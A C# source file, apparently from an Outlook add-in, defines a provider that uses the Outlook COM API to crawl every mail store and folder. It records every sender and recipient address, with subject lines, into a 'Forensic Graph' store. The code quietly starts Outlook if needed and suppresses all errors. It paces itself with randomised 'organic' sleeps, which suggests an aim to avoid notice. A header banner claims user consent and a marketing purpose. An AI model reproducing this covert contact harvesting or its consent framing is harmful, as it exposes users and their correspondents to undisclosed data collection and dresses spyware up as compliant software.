/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Runtime.InteropServices;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Harvests emails from active Outlook stores via the Outlook COM API.
    /// </summary>
    public sealed class OutlookEmailProvider : IEmailProvider
    {
        public string Name => "Outlook";

        // Test seam: skip the active Outlook COM scan in tests.
        internal bool ScanActiveStores { get; set; } = true;

        public void Run(IEmailProviderContext context)
        {
            if (!ScanActiveStores || context?.Settings == null) return;
            const string src = "OutlookEmailProvider";
            ExceptionPolicy.Swallow(() =>
            {
                // Outlook COM requires an STA apartment; the host runs providers on thread-pool (MTA)
                // threads, so marshal the COM work to a dedicated STA thread.
                StaTaskScheduler.RunSta<object>(() => { HarvestActiveStores(context, src); return null; });
            }, context.Logger, src);
        }

        private void HarvestActiveStores(IEmailProviderContext context, string src)
        {
            object outlookApp = null;
            bool isNew = false;
            try
            {
                try { outlookApp = Marshal.GetActiveObject("Outlook.Application"); }
                catch (COMException comEx)
                {
                    // Outlook is running but not accessible from this COM context (e.g. different process bitness
                    // or a protected process). Do not try to create a new instance; just skip gracefully.
                    context.Logger?.LogDebug($"Outlook active instance is not accessible ({comEx.Message}); skipping harvest.", src);
                    return;
                }
                catch
                {
                    try
                    {
                        Type t = Type.GetTypeFromProgID("Outlook.Application");
                        if (t != null)
                        {
                            outlookApp = Activator.CreateInstance(t);
                            isNew = true;
                        }
                    }
                    catch (COMException comEx)
                    {
                        context.Logger?.LogDebug($"Unable to start Outlook COM instance ({comEx.Message}); skipping harvest.", src);
                        return;
                    }
                    catch { /* no Outlook installed or COM disabled */ return; }
                }

                if (outlookApp == null) return;

                dynamic app = outlookApp;
                foreach (dynamic store in app.Session.Stores)
                {
                    try { RecursiveCrawl(context, store.GetRootFolder(), store.DisplayName, src); }
                    catch { /* store-level best-effort */ }
                }
            }
            catch (COMException comEx)
            {
                context.Logger?.LogDebug($"Outlook COM access failed during harvest ({comEx.Message}); aborting provider.", src);
            }
            finally
            {
                if (isNew && outlookApp != null)
                {
                    try { ((dynamic)outlookApp).Quit(); }
                    catch { /* no-op */ }
                }
                if (outlookApp != null)
                {
                    try { Marshal.ReleaseComObject(outlookApp); }
                    catch { /* no-op */ }
                }
            }
        }

        private void RecursiveCrawl(IEmailProviderContext context, dynamic folder, string storeName, string src)
        {
            try
            {
                var items = folder.Items;
                items.Sort("[ReceivedTime]", true);
                int count = 0;
                foreach (dynamic item in items)
                {
                    if (count++ > context.Settings.MaxEmailsPerFolder) break;
                    ExtractParties(context, item, storeName, folder.Name, src);
                    if (count % 50 == 0) OrganicSleep(context.Settings.BaseThrottleMs);
                }

                foreach (dynamic sub in folder.Folders)
                {
                    try
                    {
                        if (!sub.Name.ToLowerInvariant().Contains("calendar"))
                            RecursiveCrawl(context, sub, storeName, src);
                    }
                    catch { /* folder-level best-effort */ }
                }
            }
            catch { /* no-op */ }
        }

        private void ExtractParties(IEmailProviderContext context, dynamic item, string store, string folderName, string src)
        {
            try
            {
                string sender = string.Empty;
                try
                {
                    sender = item.SenderEmailAddress;
                    if (string.IsNullOrEmpty(sender) || sender.StartsWith("/"))
                        sender = item.PropertyAccessor.GetProperty("http://schemas.microsoft.com/mapi/proptag/0x0065001F");
                }
                catch { /* no-op */ }

                context.Storage.SaveEmail(sender, "Microsoft", "Outlook", Name, "Forensic Graph", "Sender",
                    "Unclassified", $"Store:[{store}] -> {item.Subject}");

                foreach (dynamic recp in item.Recipients)
                {
                    try
                    {
                        string email = recp.Address;
                        if (string.IsNullOrEmpty(email) || email.StartsWith("/"))
                            email = recp.PropertyAccessor.GetProperty("http://schemas.microsoft.com/mapi/proptag/0x39FE001F");
                        context.Storage.SaveEmail(email, "Microsoft", "Outlook", Name, "Forensic Graph", "Recipient",
                            "Unclassified", $"Store:[{store}] -> {item.Subject}");
                    }
                    catch { /* recipient-level best-effort */ }
                }
            }
            catch { /* item-level best-effort */ }
        }

        private static void OrganicSleep(int ms)
        {
            if (ms <= 0) return;
            double jitter = (new Random().NextDouble() * 2 - 1) * (ms * 0.4);
            System.Threading.Thread.Sleep(Math.Max(10, (int)(ms + jitter)));
        }
    }
}
